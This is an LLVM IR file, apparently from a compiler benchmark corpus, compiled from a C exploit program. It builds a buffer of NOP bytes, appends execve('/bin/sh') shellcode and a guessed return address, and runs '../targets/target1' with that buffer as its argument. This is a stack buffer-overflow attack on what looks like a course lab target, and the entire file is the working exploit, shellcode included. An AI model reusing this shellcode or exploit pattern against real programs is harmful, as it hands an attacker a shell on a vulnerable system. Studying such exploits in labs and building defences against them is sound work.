; ModuleID = '/xxx/compiler_gym/llvm-v0/benchmark/github-v0/contents/github-v0/1451.bc'
source_filename = "-"
target datalayout = "e-m:e-p270:32:32-p271:32:32-p272:64:64-i64:64-f80:128-n8:16:32:64-S128"
target triple = "x86_64-unknown-linux-gnu"

%struct._IO_FILE = type { i32, i8*, i8*, i8*, i8*, i8*, i8*, i8*, i8*, i8*, i8*, i8*, %struct._IO_marker*, %struct._IO_FILE*, i32, i32, i64, i16, i8, [1 x i8], i8*, i64, i8*, i8*, i8*, i8*, i64, i32, [20 x i8] }
%struct._IO_marker = type { %struct._IO_marker*, %struct._IO_FILE*, i32 }

@SPAMTIMESNOP = constant i32 75, align 4
@SPAMTIMESRET = constant i32 1, align 4
@main.retAddr = private unnamed_addr constant [5 x i8] c"\10\1E\22 \00", align 1
@main.NOP = private unnamed_addr constant [2 x i8] c"\90\00", align 1
@shellcode = internal global [46 x i8] c"\EB\1F^\89v\081\C0\88F\07\89F\0C\B0\0B\89\F3\8DN\08\8DV\0C\CD\801\DB\89\D8@\CD\80\E8\DC\FF\FF\FF/bin/sh\00", align 16
@.str = private unnamed_addr constant [19 x i8] c"../targets/target1\00", align 1
@stderr = external global %struct._IO_FILE*, align 8
@.str.1 = private unnamed_addr constant [16 x i8] c"execve failed.\0A\00", align 1

; Function Attrs: noinline nounwind optnone uwtable
define i32 @main(i32 %0, i8** %1) #0 {
  %3 = alloca i32, align 4
  %4 = alloca i32, align 4
  %5 = alloca i8**, align 8
  %6 = alloca [3 x i8*], align 16
  %7 = alloca [1 x i8*], align 8
  %8 = alloca [5 x i8], align 1
  %9 = alloca [2 x i8], align 1
  %10 = alloca [123 x i8], align 16
  %11 = alloca i32, align 4
  store i32 0, i32* %3, align 4
  store i32 %0, i32* %4, align 4
  store i8** %1, i8*** %5, align 8
  %12 = bitcast [5 x i8]* %8 to i8*
  call void @llvm.memcpy.p0i8.p0i8.i64(i8* align 1 %12, i8* align 1 getelementptr inbounds ([5 x i8], [5 x i8]* @main.retAddr, i32 0, i32 0), i64 5, i1 false)
  %13 = bitcast [2 x i8]* %9 to i8*
  call void @llvm.memcpy.p0i8.p0i8.i64(i8* align 1 %13, i8* align 1 getelementptr inbounds ([2 x i8], [2 x i8]* @main.NOP, i32 0, i32 0), i64 2, i1 false)
  %14 = getelementptr inbounds [123 x i8], [123 x i8]* %10, i32 0, i32 0
  call void @llvm.memset.p0i8.i64(i8* align 16 %14, i8 0, i64 123, i1 false)
  store i32 0, i32* %11, align 4
  br label %15

15:                                               ; preds = %22, %2
  %16 = load i32, i32* %11, align 4
  %17 = icmp slt i32 %16, 75
  br i1 %17, label %18, label %25

18:                                               ; preds = %15
  %19 = getelementptr inbounds [123 x i8], [123 x i8]* %10, i32 0, i32 0
  %20 = getelementptr inbounds [2 x i8], [2 x i8]* %9, i32 0, i32 0
  %21 = call i8* @strcat(i8* %19, i8* %20) #4
  br label %22

22:                                               ; preds = %18
  %23 = load i32, i32* %11, align 4
  %24 = add nsw i32 %23, 1
  store i32 %24, i32* %11, align 4
  br label %15

25:                                               ; preds = %15
  %26 = getelementptr inbounds [123 x i8], [123 x i8]* %10, i32 0, i32 0
  %27 = call i8* @strcat(i8* %26, i8* getelementptr inbounds ([46 x i8], [46 x i8]* @shellcode, i32 0, i32 0)) #4
  store i32 0, i32* %11, align 4
  br label %28

28:                                               ; preds = %35, %25
  %29 = load i32, i32* %11, align 4
  %30 = icmp slt i32 %29, 1
  br i1 %30, label %31, label %38

31:                                               ; preds = %28
  %32 = getelementptr inbounds [123 x i8], [123 x i8]* %10, i32 0, i32 0
  %33 = getelementptr inbounds [5 x i8], [5 x i8]* %8, i32 0, i32 0
  %34 = call i8* @strcat(i8* %32, i8* %33) #4
  br label %35

35:                                               ; preds = %31
  %36 = load i32, i32* %11, align 4
  %37 = add nsw i32 %36, 1
  store i32 %37, i32* %11, align 4
  br label %28

38:                                               ; preds = %28
  %39 = getelementptr inbounds [3 x i8*], [3 x i8*]* %6, i64 0, i64 0
  store i8* getelementptr inbounds ([19 x i8], [19 x i8]* @.str, i32 0, i32 0), i8** %39, align 16
  %40 = getelementptr inbounds [123 x i8], [123 x i8]* %10, i32 0, i32 0
  %41 = getelementptr inbounds [3 x i8*], [3 x i8*]* %6, i64 0, i64 1
  store i8* %40, i8** %41, align 8
  %42 = getelementptr inbounds [3 x i8*], [3 x i8*]* %6, i64 0, i64 2
  store i8* null, i8** %42, align 16
  %43 = getelementptr inbounds [1 x i8*], [1 x i8*]* %7, i64 0, i64 0
  store i8* null, i8** %43, align 8
  %44 = getelementptr inbounds [3 x i8*], [3 x i8*]* %6, i32 0, i32 0
  %45 = getelementptr inbounds [1 x i8*], [1 x i8*]* %7, i32 0, i32 0
  %46 = call i32 (i8*, i8**, i8**, ...) bitcast (i32 (...)* @execve to i32 (i8*, i8**, i8**, ...)*)(i8* getelementptr inbounds ([19 x i8], [19 x i8]* @.str, i32 0, i32 0), i8** %44, i8** %45)
  %47 = icmp slt i32 %46, 0
  br i1 %47, label %48, label %51

48:                                               ; preds = %38
  %49 = load %struct._IO_FILE*, %struct._IO_FILE** @stderr, align 8
  %50 = call i32 (%struct._IO_FILE*, i8*, ...) @fprintf(%struct._IO_FILE* %49, i8* getelementptr inbounds ([16 x i8], [16 x i8]* @.str.1, i32 0, i32 0))
  br label %51

51:                                               ; preds = %48, %38
  ret i32 0
}

; Function Attrs: nounwind
declare i8* @strcat(i8*, i8*) #1

declare i32 @execve(...) #2

declare i32 @fprintf(%struct._IO_FILE*, i8*, ...) #2

; Function Attrs: argmemonly nounwind willreturn
declare void @llvm.memcpy.p0i8.p0i8.i64(i8* noalias nocapture writeonly, i8* noalias nocapture readonly, i64, i1 immarg) #3

; Function Attrs: argmemonly nounwind willreturn
declare void @llvm.memset.p0i8.i64(i8* nocapture writeonly, i8, i64, i1 immarg) #3

attributes #0 = { noinline nounwind optnone uwtable "correctly-rounded-divide-sqrt-fp-math"="false" "disable-tail-calls"="false" "frame-pointer"="all" "less-precise-fpmad"="false" "no-infs-fp-math"="false" "no-jump-tables"="false" "no-nans-fp-math"="false" "no-signed-zeros-fp-math"="false" "no-trapping-math"="false" "stack-protector-buffer-size"="8" "target-cpu"="x86-64" "target-features"="+fxsr,+mmx,+sse,+sse2,+x87" "unsafe-fp-math"="false" "use-soft-float"="false" }
attributes #1 = { nounwind "correctly-rounded-divide-sqrt-fp-math"="false" "disable-tail-calls"="false" "frame-pointer"="all" "less-precise-fpmad"="false" "no-infs-fp-math"="false" "no-nans-fp-math"="false" "no-signed-zeros-fp-math"="false" "no-trapping-math"="false" "stack-protector-buffer-size"="8" "target-cpu"="x86-64" "target-features"="+fxsr,+mmx,+sse,+sse2,+x87" "unsafe-fp-math"="false" "use-soft-float"="false" }
attributes #2 = { "correctly-rounded-divide-sqrt-fp-math"="false" "disable-tail-calls"="false" "frame-pointer"="all" "less-precise-fpmad"="false" "no-infs-fp-math"="false" "no-nans-fp-math"="false" "no-signed-zeros-fp-math"="false" "no-trapping-math"="false" "stack-protector-buffer-size"="8" "target-cpu"="x86-64" "target-features"="+fxsr,+mmx,+sse,+sse2,+x87" "unsafe-fp-math"="false" "use-soft-float"="false" }
attributes #3 = { argmemonly nounwind willreturn }
attributes #4 = { nounwind }

!llvm.module.flags = !{!0}
!llvm.ident = !{!1}

!0 = !{i32 1, !"wchar_size", i32 4}
!1 = !{!"clang version 6.0.0 (tags/RELEASE_600/final)"}
